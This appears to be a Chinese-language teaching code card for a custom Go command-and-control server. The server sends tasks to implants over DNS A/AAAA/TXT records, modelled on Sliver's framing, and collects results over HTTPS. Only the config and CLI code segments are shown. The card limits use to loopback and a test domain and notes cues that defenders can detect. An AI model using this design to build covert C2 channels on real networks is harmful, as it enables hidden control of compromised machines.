# 自研 DNS 与 HTTP 混合 C2 服务端（R-C2X-96）
语言/运行时：Go 1.22+（清单 R-C2X-96 记 Go 1.21+，按 D02 第 8 节基线取 1.22+；标准库 `net/http`、`crypto/tls`、`crypto/x509`、`encoding/base32`、`encoding/base64`、`net` 与 `golang.org/x/net/dns/dnsmessage`） ｜ 平台与架构：Linux 服务端（仅回环或隔离靶场私网监听） ｜ 依赖与版本：Go 1.22+、`golang.org/x/net` v0.33.0（`golang.org/x/net/dns/dnsmessage`）、OpenSSL 3.2+（生成令牌示例，核对按 3.5 LTS）、jq 1.7+（配置与日志校验） ｜ 前提与权限：仅已授权隔离靶场；自建测试域 `<DNS_DOMAIN>` 与本地解析器，不配置真实公网域名；UDP/TCP 53 特权端口需 root，非特权靶场用 5353；`<AUTH_TOKEN>` 从环境变量或未入库配置文件注入 ｜ 动作：DNS 侧 UDP/TCP 53 用 `dnsmessage.Message.Unpack` 解析 `<seq>.<session>.<domain>` → 解码为 `DNSMessage{Type,ID,Start,Stop,Size,Data}` → 按 `DNSMessageType` 分支以 `A`/`AAAA`/`TXT`（`dnsmessage.TXTResource`）分片应答任务，无任务回 `dnsmessage.RCodeNameError` 或 `dns_idle` 地址；HTTP 侧 HTTPS `POST /result` 令牌校验后收 `session_id`/`task_id`/base64 结果与 DNS 重装缓冲配对；内存 `sessions map[string]*Session` 保存下一条任务、分片重装缓冲与过期时间，配 `sync.Mutex`；`net.Resolver{PreferGo: true, Dial: ...}` 指向本地 127.0.0.1 解析器做回环配对自检 ｜ 占位符：`<DNS_LISTEN_ADDR>`、`<DNS_DOMAIN>`、`<HTTP_PORT>`、`<CHUNK_SIZE>`、`<DNS_TTL>`、`<DNS_SERVER>`、`<AUTH_TOKEN>`、`<TLS_CA>`、`<TLS_CERT>`、`<TLS_KEY>`、`<LOG_FILE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>`、`<SESSION_ID>`、`<TASK_ID>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-96 的完整可构建 Go 单文件教学实现，源文件保存为 `自研DNS与HTTP混合C2服务端.go`（UTF-8 无 BOM）。程序在隔离靶场或本机回环上同时启动两类监听：DNS 权威侧在 UDP/TCP 上解析 `<seq>.<session>.<domain>`，把 `<seq>` 标签解码为与 Sliver `DNSMessage{Type, ID, Start, Stop, Size, Data}` 对齐的紧凑帧，按 `DNSMessageType` 分支以 `A`/`AAAA`/`TXT` 分片应答内存中的下一条任务；HTTP 侧在 HTTPS 上提供 `POST /result`，校验 `<AUTH_TOKEN>` 后接收 `session_id`/`task_id`/base64 结果，并与 DNS 侧 `msgDataFromImplant` 重装缓冲配对。共享状态集中在内存 `sessions map[string]*Session`，由单个 `sync.Mutex` 保护；每个会话保存下一条任务、按偏移索引的重装缓冲与过期时间。卡内 `--labcheck` 用 `net.Resolver{PreferGo: true, Dial: ...}` 指向本地 `127.0.0.1` 解析器，走完「DNS 取任务分片 → DNS 确认 → DNS 上行分片 → HTTPS 回传结果」的配对流程，供防守方观察 DNS 会话与 HTTP 回传的时间相关性和字段关联。

边界：只使用回环地址、RFC 6761 保留测试域 `lab.test`、本地自签测试证书与环境变量注入的临时令牌；不递归转发、不查询上游解析器、不配置真实公网域名、不连接外部主机、不执行任何任务命令、不写真实凭据或密钥。任务与结果字节仅存于内存并在 JSON Lines 日志中记长度，不落盘保存原文。`--selftest` 只做离线编解码与状态机自检，不绑定端口、不发网络包；`--labcheck` 仅在回环地址上临时监听并立即关闭。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。字段对照 [Sliver DNS protobuf 定义](../../Sliver/protobuf/dnspb/dns.proto)、[Sliver DNS 标签编码与分片](../sliver/DNS标签编码与分片.md)（R-C2X-04）与 [DNS 权威服务端与 TXT/A 记录编解码](../transport/DNS权威服务端编解码.md)（R-C2X-61）；HTTP 侧与 [自研 HTTP C2 服务端](自研HTTPC2服务端.md)（R-C2X-95）使用同一套 D02 令牌、TLS 与日志口径。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`<seq>` 标签与 `DNSMessage` 字段映射**。`q.Name` 转小写并去尾点后剥离 `.<DNS_DOMAIN>`，剩余必须恰好是 2 个标签 `<seq>.<session>`；`<session>` 为 D02 规定的 16 位小写十六进制 `^[0-9a-f]{16}$`。`<seq>` 是 RFC 4648 base32 无填充、小写的紧凑二进制帧（17 字节头 + 可选 `Data`）：偏移 0 为 `Type`（1 字节，与 `Sliver/protobuf/dnspb/dns.proto` 的 `DNSMessageType` 枚举同号：`NOP=0`、`INIT=2`、`POLL=3`、`CLOSE=4`、`DATA_FROM_IMPLANT=8`、`CLEAR=9`）；偏移 1–4 为 `ID`（uint32 大端，按该 proto 注释为「8 位消息 ID + 24 位 DNS 会话 ID」，与 `<session>` 标签分工不同）；偏移 5–8 为 `Start`，9–12 为 `Stop`，13–16 为 `Size`（均为 uint32 大端）；17 字节以后为 `Data`。17+21=38 字节经 base32 无填充编码为 61 字符，不超过 RFC 1035 的 63 字节标签上限，因此 `<CHUNK_SIZE>` 硬上限取 21、默认 16；超长标签在编码阶段即拒绝。长而高熵的 `<seq>` 标签本身就是检测线索。
2. **`dnsmessage.Message` 解析与双传输实例**。UDP 与 TCP 两个 `net.Listen` 实例共享同一个 `handlePacket` 与 `Store`；TCP 按 RFC 1035 在每条报文前加 2 字节大端长度前缀。应答的 `Header.ID` **必须原样复制请求 `req.Header.ID`**（DNS 事务 ID 由客户端随机生成）并置 `Response=true`、`Authoritative=true`、`RecursionAvailable=false`；`Questions` 原样回填。无 EDNS0 时 UDP 应答上限 512 字节，打包后超限置 `Truncated=true` 并清空 `Answers`，引导客户端改走 TCP；TC 应答不缓存。
3. **查询类型与分片应答**。任务下行由 `msgPOLL` 触发，服务端按 `Start` 从 `Session.NextTask.Data` 切 [Start, Stop)：`A` 每片最多 4 字节（`dnsmessage.AResource`），`AAAA` 每片最多 16 字节（`dnsmessage.AAAAResource`），`TXT` 每片最多 `<CHUNK_SIZE>` 字节并做 base32 编码后放入 `dnsmessage.TXTResource{TXT: []string{...}}`（单串 ≤255 字符）。不足 4/16 字节的 A/AAAA 尾部补零，客户端按 `Stop-Start` 裁剪；全部 RR 的 `TTL` 固定 `<DNS_TTL>`（默认 0 秒，禁用解析器缓存）。
4. **无任务的两种分支**。`msgPOLL` 的 `Start >= len(task.Data)` 或会话无 `NextTask` 时回 `dnsmessage.RCodeNameError`（NXDOMAIN），不附 SOA 记录以免解析器施加长负缓存；`msgNOP`/`msgINIT` 在无任务时回 `dns_idle` 哨兵地址（`A` 为 `127.0.0.1`、`AAAA` 为 `::1`、`TXT` 为 `"idle"`），该地址只表示「无任务」，**不是连接目标**。未知域后缀、标签数不是 2、`session` 格式错误或未知 `Type` 一律回 NXDOMAIN，与「会话存在但无任务」在语义上分开记录。
5. **上行分片与重装缓冲**。`msgDataFromImplant` 把上报数据放在 `<seq>` 标签的 `Data` 字段（≤`<CHUNK_SIZE>` 字节），`Start`/`Size` 标明偏移与总长；服务端按 `(session, Start)` 写入 `Session.Chunks map[uint32][]byte`。`Start+len(Data) > Size` 或同一 `Start` 内容冲突的分片直接丢弃，不污染缓冲；累计字节等于 `Size` 时视为重装完成，供随后 `POST /result` 计算 `dns_reasm_bytes` 作为配对证据。`msgClear` 清空缓冲，`msgCLOSE` 清除 `NextTask` 并标记任务已确认。
6. **`sessions map[string]*Session` 与 `sync.Mutex`**。`Store.mu` 保护 `sessions`、`tasks`、`results` 与全部缓冲读写；`touch` 在锁内先执行 `pruneLocked` 删除 `ExpiresAt` 已过的会话，再创建或刷新会话。`currentTask` 在锁内复制 `Task`（含 `Data` 深拷贝）后返回，避免 Handler 持指针跨锁访问；`enqueueTask` 只设置 `NextTask` 和 `tasks[task_id]`，`completeResult` 做 `pending → completed` 幂等迁移。UDP 每包一个 goroutine、TCP 每连接一个 goroutine，DNS 与 HTTP 共享同一把锁，日志器另用自己的 `sync.Mutex` 且总在 Store 锁外调用。
7. **HTTPS `POST /result` 与 DNS 配对**。请求头须恰好一个 `Authorization: Bearer <AUTH_TOKEN>`，服务端比较令牌 SHA-256 摘要并用 `crypto/subtle.ConstantTimeCompare` 校验，不打印令牌；请求体为严格 JSON 对象 `{session_id, task_id, result_b64}`，`result_b64` 用标准 Base64 解码且 ≤512 KiB。按 `session_id` 与 `task_id` 定位任务，核对归属后记完成并追加内存 `ResultRecord`（只记字节数与 `dns_reasm_bytes`，不记结果原文）；重复回传幂等返回 `200` 且不重复记记录。配对流程见第 15 段 `runLabCheck`。
8. **操作端 `POST /task` 与 `GET /healthz`**。`POST /task` 使用同一 `<AUTH_TOKEN>`（教学简化，不另设操作员令牌），收 `{session_id, task_id, data_b64}` 后调用 `enqueueTask` 写入 `NextTask`；会话须先由 DNS `msgNOP`/`msgINIT` 查询创建，否则返回 `404 E_NOT_FOUND`。`GET /healthz` 不鉴权，只返回 `200` 与 `{"v":1,"type":"ack","rc":0,"err":"E_OK","data":"ok"}`，供探活与基线巡检识别。
9. **`net.Resolver{PreferGo: true, Dial: ...}` 回环自检**。`runLabCheck` 的 Dial 回调按 `network` 前缀选择 `udp`/`tcp` 并直连 `cfg.DNSListenAddr`（仅允许回环），完全绕过 `/etc/resolv.conf` 与系统解析器，不查真实域名；用 `LookupIPAddr` 触发 `msgINIT`/`msgCLOSE` 与上行分片确认，用单 Question 原始 UDP 查询逐一核对 A/AAAA/TXT 任务分片，再用 `net/http.Client` 携带 `<TLS_CA>` 根证书池访问 `https://<回环主机>:<HTTP_PORT>/result`（不使用跳过校验的 `-k`）。`--selftest` 则是纯离线模式：临时目录核对证书与编码往返，不监听。
10. **错误码、日志脱敏与 D02/D03/D04 差异**。配置与运行失败按 D02 第 5.1 节退出码 0–4 与第 5.2 节短码归类；HTTP 错误按 D03 `error` 信封（`rc`、`err`、`data` 单行）映射 `400`/`401`/`404`/`409`/`413`/`503`。日志不输出 `<AUTH_TOKEN>`、完整 `<seq>` 标签、任务或结果原文。与 D04 的差异：本卡结果端点为 `POST /result` 且无 D03 信封包裹，任务下发走 DNS 而非 `GET /poll`，操作端入队为 `POST /task` 而非 `<URI>/operator/tasks`，结果只存内存不落 `<RESULTS_FILE>`，未实现任务租约、限流与长轮询；这些是需求行 R-C2X-96 限定范围，不冒充 D04 完整实现。

## 配置、占位符与日志

占位符按 D02 第 2 节命名并沿用四层注入（命令行 > `CSKF_*` 环境变量 > JSON 小写下划线字段 > 编译期默认值）；只列本卡用到的项。`<DNS_LISTEN_ADDR>`、`<DNS_DOMAIN>`、`<HTTP_PORT>`、`<CHUNK_SIZE>`、`<TASK_ID>` 为清单 R-C2X-96 指定项；`<DNS_TTL>`、`<DNS_SERVER>`、`<AUTH_TOKEN>` 为本卡 DNS/HTTP 配对必需项，按 D02 第 7.2 节登记，沿用同一规则。`<AUTH_TOKEN>` 无命令行参数、无默认值，只从 `CSKF_AUTH_TOKEN` 或未入库配置文件读取。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<DNS_LISTEN_ADDR>` | ip[:port]，默认 `127.0.0.1:5353` | `dns_listen_addr` | `CSKF_DNS_LISTEN_ADDR` | `--dns-listen-addr` | UDP/TCP DNS 监听；仅回环或私网 IP 字面量，53 需 root，非特权用 5353 |
| `<DNS_DOMAIN>` | host，默认 `lab.test`（D02 `<DOMAIN>`） | `domain` | `CSKF_DOMAIN` | `--dns-domain` | 权威后缀；小写 FQDN ≤253 字符，各段不以 `-` 开头/结尾 |
| `<HTTP_PORT>` | uint16，默认 `8443` | `http_port` | `CSKF_HTTP_PORT` | `--http-port` | HTTPS 监听端口，1–65535；与 DNS 共用监听 IP |
| `<CHUNK_SIZE>` | uint32 字节，默认 `16` | `chunk_size` | `CSKF_CHUNK_SIZE` | `--chunk-size` | 1–21；TXT 与上行 `<seq>` 标签原始分片上限，受 63 字节标签约束 |
| `<DNS_TTL>` | uint32 秒，默认 `0` | `dns_ttl` | `CSKF_DNS_TTL` | `--dns-ttl` | 0–3600；全部应答 RR 固定 TTL，默认 0 禁用缓存 |
| `<DNS_SERVER>` | ip[:port]，默认等于 `<DNS_LISTEN_ADDR>`（D02 `<DNS_SERVER>`） | `dns_server` | `CSKF_DNS_SERVER` | `--dns-server` | 仅 `--labcheck` 客户端 Dial 使用，必须为回环或私网 |
| `<AUTH_TOKEN>` | secret，必填，16–256 字符 `[A-Za-z0-9._~-]`（D02） | `auth_token` | `CSKF_AUTH_TOKEN` | 无 | HTTPS `/result` 与 `/task` 令牌；不入日志、不入库，示例留空 |
| `<TLS_CA>` | path，默认 `./certs/ca.crt`（D02） | `tls_ca` | `CSKF_TLS_CA` | `--tls-ca` | 本地自签测试 CA；不存在时与证书一起生成 |
| `<TLS_CERT>` | path，默认 `./certs/server.crt`（D02） | `tls_cert` | `CSKF_TLS_CERT` | `--tls-cert` | 服务端证书；自签或测试 CA 签发 |
| `<TLS_KEY>` | path，默认 `./certs/server.key`（D02） | `tls_key` | `CSKF_TLS_KEY` | `--tls-key` | 服务端私钥，POSIX `0600`；不提交、不写日志 |
| `<LOG_FILE>` | path，默认 `./cskf.jsonl`（D02） | `log_file` | `CSKF_LOG_FILE` | `--log-file` | JSON Lines 追加写；`-` 表示写 `stderr`；自检固定写 `stderr` |
| `<LOG_LEVEL>` | enum，默认 `INFO`（D02） | `log_level` | `CSKF_LOG_LEVEL` | `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR`，低于该级别不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`（D02） | —（入口） | `CSKF_CONFIG` | `--config` | 可选 JSON；≤1 MiB、UTF-8 无 BOM、顶层对象；显式指定却不存在退出 1 |
| `<SESSION_ID>` | string，16 位小写十六进制或 `""`（D02） | —（运行期生成） | — | — | 线格式字段；示例 `a1b2c3d4e5f60718` 仅示意 |
| `<TASK_ID>` | string，16 位小写十六进制或 `""`（D02） | —（运行期生成） | — | — | 线格式字段；示例 `0f1e2d3c4b5a6978` 仅示意 |

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，无注释与尾随逗号；`auth_token` 留空表示不在此文件提供，运行时用环境变量注入）：

```json
{
  "dns_listen_addr": "127.0.0.1:5353",
  "domain": "lab.test",
  "http_port": 8443,
  "chunk_size": 16,
  "dns_ttl": 0,
  "dns_server": "127.0.0.1:5353",
  "auth_token": "",
  "tls_ca": "./certs/ca.crt",
  "tls_cert": "./certs/server.crt",
  "tls_key": "./certs/server.key",
  "log_file": "./cskf.jsonl",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`auth_token` 留空时必须用 `CSKF_AUTH_TOKEN`（16–256 字符，可用 `openssl rand -hex 16` 生成 32 字符）覆盖；含真实令牌的配置文件不得入库；四层合并顺序为命令行 > `CSKF_*` > JSON > 默认值，显式 `--config` 不存在退出 1（`E_ARG`），JSON 语法错/BOM/重复键/顶层非对象/超 1 MiB 退出 3（`E_JSON`），字段类型不符退出 3（`E_VERIFY`），数值越界或枚举非法退出 1（`E_ARG`）。
检测/噪声：读取配置文件不产生目标侧行为；`config.loaded` 只记监听地址、权威后缀、HTTP 端口与模式标记，不打印令牌、完整 `<seq>` 标签或配置全文；未知字段只记数量（`config.unknown_fields`）。

`<LOG_FILE>`（或自检时 `stderr`）按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `server`）、`event`、`session_id`（无则 `""`）、`task_id`（无则 `""`）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`remote_addr`、`bytes`、`duration_ms`。事件名：`config.loaded`、`config.unknown_fields`、`cert.generated`、`cert.loaded`、`dns.started`、`dns.shutdown`、`dns.nxdomain`、`dns.task_chunk`、`dns.result_chunk`、`dns.truncated`、`dns.malformed`、`http.request`、`http.result`、`http.task`、`auth.fail`、`request.failed`、`selftest.ok`、`labcheck.ok`、`fatal`。一条虚构的配对流程日志示例（时间戳、会话 ID 与任务 ID 为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"server","event":"cert.generated","session_id":"","task_id":"","rc":0,"msg":"self-signed test CA and server certificate generated","bytes":3120}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"server","event":"dns.started","session_id":"","task_id":"","rc":0,"msg":"dns authoritative listeners started","remote_addr":"127.0.0.1:5353"}
{"ts":"2026-12-23T08:00:00.160Z","level":"INFO","component":"server","event":"http.request","session_id":"","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"task enqueued for session","remote_addr":"127.0.0.1:51520","bytes":72}
{"ts":"2026-12-23T08:00:01.010Z","level":"INFO","component":"server","event":"dns.task_chunk","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"dns TXT task chunk served","remote_addr":"127.0.0.1:51515","bytes":16}
{"ts":"2026-12-23T08:00:01.220Z","level":"INFO","component":"server","event":"dns.result_chunk","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"dns upstream chunk buffered","remote_addr":"127.0.0.1:51516","bytes":12}
{"ts":"2026-12-23T08:00:01.400Z","level":"INFO","component":"server","event":"http.result","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"result paired with dns session reassembly","remote_addr":"127.0.0.1:51522","bytes":24}
```
条件：仅在已授权隔离靶场运行；日志写到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`dns.task_chunk` 与 `dns.result_chunk` 的 `bytes` 是原始分片字节数，不是 DNS 报文长度。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 与 `err` 不含 `<AUTH_TOKEN>`、完整 `<seq>` 标签、任务或结果原文；失败鉴权记 `auth.fail`，其余 4xx 记 `request.failed`，可按 `session_id` 串联 DNS 分片与 HTTP 回传。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；`--labcheck` 回环配对通过；服务端收到 `SIGINT`/`SIGTERM` 且 `Shutdown(ctx)` 在 5 秒内完成 |
| 1 | `E_ARG` | 未知参数/缺值/数字参数语法错；`<DNS_LISTEN_ADDR>` 或 `<DNS_SERVER>` 非回环或私网 IP；`<DNS_DOMAIN>` 非法；`<HTTP_PORT>`、`<CHUNK_SIZE>`、`<DNS_TTL>`、`<LOG_LEVEL>` 越界或非法；`<AUTH_TOKEN>` 缺失或格式不符；路径为空、超 260 字符或含 `..`；显式 `--config` 不存在或为目录 |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | DNS UDP/TCP 或 HTTPS 监听端口被占用、系统监听错误（`E_NET`）；`Shutdown` 超时（`E_TIMEOUT`）；日志/证书非权限类写入错误、随机源失败、回环自检 HTTP 或 DNS 往返失败（`E_INTERNAL`） |
| 3 | `E_JSON` / `E_VERIFY` | 配置或 HTTP 请求体 BOM、非 UTF-8、重复键、非对象、超 1 MiB、畸形 JSON（`E_JSON`）；配置字段类型不符、证书不完整或 PEM 解析失败、Base64 非法、回环自检内容不一致、离线自检断言失败（`E_VERIFY`） |
| 4 | `E_PERM` / `E_AUTH` | 配置文件、日志文件、证书目录或监听端口权限不足（`E_PERM`）；运行期 `401` 鉴权失败以日志记录并继续服务，不直接退出进程（`E_AUTH`） |

构建：`go mod init cskf-lab && go get golang.org/x/net@v0.33.0 && go build -o dc2server 自研DNS与HTTP混合C2服务端.go`（Go 1.22+ 与 `golang.org/x/net` v0.33.0；仅在隔离靶场临时目录执行，编译产物不提交；`gofmt -l 自研DNS与HTTP混合C2服务端.go` 应为空）。

校验：`CSKF_AUTH_TOKEN=$(openssl rand -hex 16) ./dc2server --selftest`（离线：临时目录生成并加载自签 CA/服务端证书、校验 `MinVersion=TLS1.3`、`<seq>` 编解码往返与 63 字节标签上限、内存会话/分片/配对状态机及严格 JSON 重复键拒绝；不打开监听端口，期望末行 `selftest ok: ... no_network=1` 且退出码 0；回环配对另用 `CSKF_AUTH_TOKEN=$(openssl rand -hex 16) ./dc2server --labcheck`）。

## 代码单元

源码按职责分为 16 段；下方每段按源码顺序排列，依次是解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行。各段按序拼合（去掉每块首行的段标注注释）即得完整的 `自研DNS与HTTP混合C2服务端.go`，由上方 `构建：`/`校验：` 命令直接处理。

### 1. 文件头、导入、常量与配置/错误类型

本段声明源文件用途、安全边界与依赖，导入 Go 标准库与 `golang.org/x/net/dns/dnsmessage`，并定义运行常量、`DNSMessageType` 枚举子集、输入正则、四层配置结构、命令行选项与携带退出码/短码的 `CardError`。

```go
// 自研DNS与HTTP混合C2服务端.go 第 1/16 段：文件头、导入、常量与配置/错误类型
// 用途：R-C2X-96 隔离靶场教学服务端；DNS 侧按 <seq>.<session>.<domain> 提供权威分片应答，
//       HTTP 侧以 HTTPS POST /result 接收 base64 结果与 DNS 重装缓冲配对。
// 输入：--config 或 CSKF_CONFIG 指向的 JSON 配置、CSKF_* 环境变量与命令行参数；
//       <AUTH_TOKEN> 只从环境变量或未入库配置文件读取，不写入源码与日志。
// 依赖：Go 1.22+、golang.org/x/net v0.33.0 的 golang.org/x/net/dns/dnsmessage。
// 输出：<LOG_FILE> 或 stderr 上的 D02 JSON Lines 日志；退出码 0-4 按 D02 第 5.1 节。
// 安全边界：仅监听回环或隔离靶场私网；自签测试证书；不查真实域名、不连接外部主机。
package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base32"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"errors"
	"flag"
	"fmt"
	"io"
	stdlog "log"
	"math/big"
	"net"
	"net/http"
	"os"
	"os/signal"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf8"

	"golang.org/x/net/dns/dnsmessage"
)

// 运行常量：默认值只用于本机回环或隔离靶场，对应 D02 基线与清单 R-C2X-96 的约束。
const (
	componentName        = "server"           // D02 日志 component 固定短名
	defaultDNSListenAddr = "127.0.0.1:5353"   // <DNS_LISTEN_ADDR>：非特权靶场默认端口
	defaultDNSDomain     = "lab.test"         // <DNS_DOMAIN>：RFC 6761 保留测试域
	defaultHTTPPort      = 8443               // <HTTP_PORT>：HTTPS 监听端口
	defaultChunkSize     = 16                 // <CHUNK_SIZE>：单标签原始分片上限
	maxChunkSize         = 21                 // 17 字节头 + 21 字节 Data = 38 字节 → base32 61 字符
	defaultDNSTTL        = 0                  // <DNS_TTL>：0 秒禁用解析器缓存
	maxDNSTTL            = 3600               // 允许的最大 TTL（秒）
	headerLen            = 17                 // Type(1)+ID(4)+Start(4)+Stop(4)+Size(4)
	maxLabelBytes        = 63                 // RFC 1035 单标签字节上限
	maxUDPAnswer         = 512                // 无 EDNS0 的 UDP 应答上限，超限置 TC=1
	maxConfigBytes       = 1048576            // 配置文件上限 1 MiB
	maxRequestBody       = 262144             // HTTP 请求体上限 256 KiB
	maxResultBytes       = 524288             // 单条结果或任务上限 512 KiB
	maxLogMsg            = 256                // D02 msg 长度上限
	sessionTTL           = 300 * time.Second  // 内存会话默认过期时长
	readHeaderTimeout    = 5 * time.Second    // 慢速请求头防护
	readTimeout          = 10 * time.Second   // 单请求/单 DNS 连接读取上限
	writeTimeout         = 15 * time.Second   // HTTP 写超时
	shutdownTimeout      = 5 * time.Second    // 优雅退出上限
)

// DNSMessageType 枚举取值对照 Sliver/protobuf/dnspb/dns.proto（NOP=0、INIT=2、POLL=3、
// CLOSE=4、DATA_FROM_IMPLANT=8、CLEAR=9），本卡按同一编号子集实现教学口径。
const (
	msgNOP             uint8 = 0 // 心跳/无任务探测（FINGERPRINT）
	msgINIT            uint8 = 2 // 会话初始化
	msgPOLL            uint8 = 3 // 请求下一条任务分片，应答承载 A/AAAA/TXT
	msgCLOSE           uint8 = 4 // 任务确认，清空下一条任务
	msgDataFromImplant uint8 = 8 // 上行结果分片，Data 放在 <seq> 标签内
	msgClear           uint8 = 9 // 清空会话分片重装缓冲
)

// 输入校验正则与 base32 编码器：base32 无填充（RFC 4648），仅产生 DNS 标签安全字符。
var (
	b32NoPad      = base32.StdEncoding.WithPadding(base32.NoPadding)
	hexIDPattern  = regexp.MustCompile(`^[0-9a-f]{16}$`)
	tokenPattern  = regexp.MustCompile(`^[A-Za-z0-9._~-]{16,256}$`)
	domainPattern = regexp.MustCompile(`^[a-z0-9.-]{1,253}$`)
	levelPattern  = regexp.MustCompile(`^(DEBUG|INFO|WARN|ERROR)$`)
)

// Config 保存四层合并后的最终配置，启动阶段写入一次，服务运行期只读。
type Config struct {
	DNSListenAddr string `json:"dns_listen_addr"` // <DNS_LISTEN_ADDR>：UDP/TCP 监听 host:port
	DNSDomain     string `json:"domain"`          // <DNS_DOMAIN>：权威后缀
	HTTPPort      int    `json:"http_port"`       // <HTTP_PORT>：HTTPS 端口
	ChunkSize     int    `json:"chunk_size"`      // <CHUNK_SIZE>：TXT/上行分片上限
	DNSTTL        uint32 `json:"dns_ttl"`         // <DNS_TTL>：全部应答 RR 的 TTL
	DNSServer     string `json:"dns_server"`      // <DNS_SERVER>：回环自检解析器地址
	AuthToken     string `json:"auth_token"`      // <AUTH_TOKEN>：HTTPS 令牌，不入日志
	TLSCA         string `json:"tls_ca"`          // <TLS_CA>：测试 CA 路径
	TLSCert       string `json:"tls_cert"`        // <TLS_CERT>：服务端证书路径
	TLSKey        string `json:"tls_key"`         // <TLS_KEY>：服务端私钥路径
	LogFile       string `json:"log_file"`        // <LOG_FILE>：JSON Lines 路径
	LogLevel      string `json:"log_level"`       // <LOG_LEVEL>：日志过滤级别
	Selftest      bool   `json:"-"`               // 离线自检标记，不来自配置
	LabCheck      bool   `json:"-"`               // 回环配对自检标记，不来自配置
	UnknownKeys   int    `json:"-"`               // 忽略的未知配置字段数量
}

// Options 保存命令行解析结果；空字符串与 -1 表示该层未显式指定，由 mergeConfig 补默认。
type Options struct {
	ConfigPath    string
	DNSListenAddr string
	DNSDomain     string
	HTTPPort      int
	ChunkSize     int
	DNSTTL        int
	DNSServer     string
	LogFile       string
	LogLevel      string
	Selftest      bool
	LabCheck      bool
}

// CardError 携带 D02 第 5.1 节退出码与第 5.2 节错误短码，统一由 realMain 归类输出。
type CardError struct {
	Code   int
	Short  string
	Detail string
}

// newErr 构造受控错误；Detail 只写可迁移原因，不写令牌、载荷或完整 <seq> 标签。
func newErr(code int, short, detail string) *CardError {
	return &CardError{Code: code, Short: short, Detail: detail}
}

// Error 实现 error 接口，供标准库与日志器按短码输出。
func (e *CardError) Error() string {
	return e.Short + ": " + e.Detail
}
```
条件：见卡头前提；`golang.org/x/net/dns/dnsmessage` 需通过 `go get golang.org/x/net@v0.33.0` 引入，不依赖真实域名解析。
检测/噪声：本段仅声明类型与常量，无独立运行行为，随主流程（配置加载与 DNS 解析）触发。

### 2. 命令行解析与四层配置合并

本段解析命令行选项并按 D02 第 3 节合并命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认值；显式 `--config` 不存在退出 1（`E_ARG`），JSON 或环境变量类型不符退出 3（`E_JSON`/`E_VERIFY`）。

```go
// 自研DNS与HTTP混合C2服务端.go 第 2/16 段：命令行解析与四层配置合并
// parseCLI 解析命令行参数；返回选项、是否请求帮助与受控错误。
// 未知选项、缺值或位置参数返回 1/E_ARG；--help/-h 返回 help=true。
func parseCLI(args []string) (*Options, bool, *CardError) {
	fs := flag.NewFlagSet("dc2server", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	o := &Options{HTTPPort: -1, ChunkSize: -1, DNSTTL: -1}
	fs.StringVar(&o.ConfigPath, "config", "", "JSON 配置文件路径")
	fs.StringVar(&o.DNSListenAddr, "dns-listen-addr", "", "<DNS_LISTEN_ADDR> host:port")
	fs.StringVar(&o.DNSDomain, "dns-domain", "", "<DNS_DOMAIN> 权威后缀")
	fs.IntVar(&o.HTTPPort, "http-port", -1, "<HTTP_PORT> HTTPS 端口")
	fs.IntVar(&o.ChunkSize, "chunk-size", -1, "<CHUNK_SIZE> 单分片字节数")
	fs.IntVar(&o.DNSTTL, "dns-ttl", -1, "<DNS_TTL> 应答 TTL 秒")
	fs.StringVar(&o.DNSServer, "dns-server", "", "<DNS_SERVER> 回环自检解析器地址")
	fs.StringVar(&o.LogFile, "log-file", "", "<LOG_FILE> 日志路径或 -")
	fs.StringVar(&o.LogLevel, "log-level", "", "<LOG_LEVEL> DEBUG/INFO/WARN/ERROR")
	fs.BoolVar(&o.Selftest, "selftest", false, "离线自检，不监听端口")
	fs.BoolVar(&o.LabCheck, "labcheck", false, "回环 DNS 与 HTTP 配对自检")
	// flag 包把 -h/--help 转为 flag.ErrHelp，单独返回帮助标记而不是错误
	if err := fs.Parse(args); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return o, true, nil
		}
		return nil, false, newErr(1, "E_ARG", "invalid command line")
	}
	// 本卡不接受位置参数，避免把域名或地址误当作额外输入
	if fs.NArg() > 0 {
		return nil, false, newErr(1, "E_ARG", "unexpected positional argument")
	}
	return o, false, nil
}

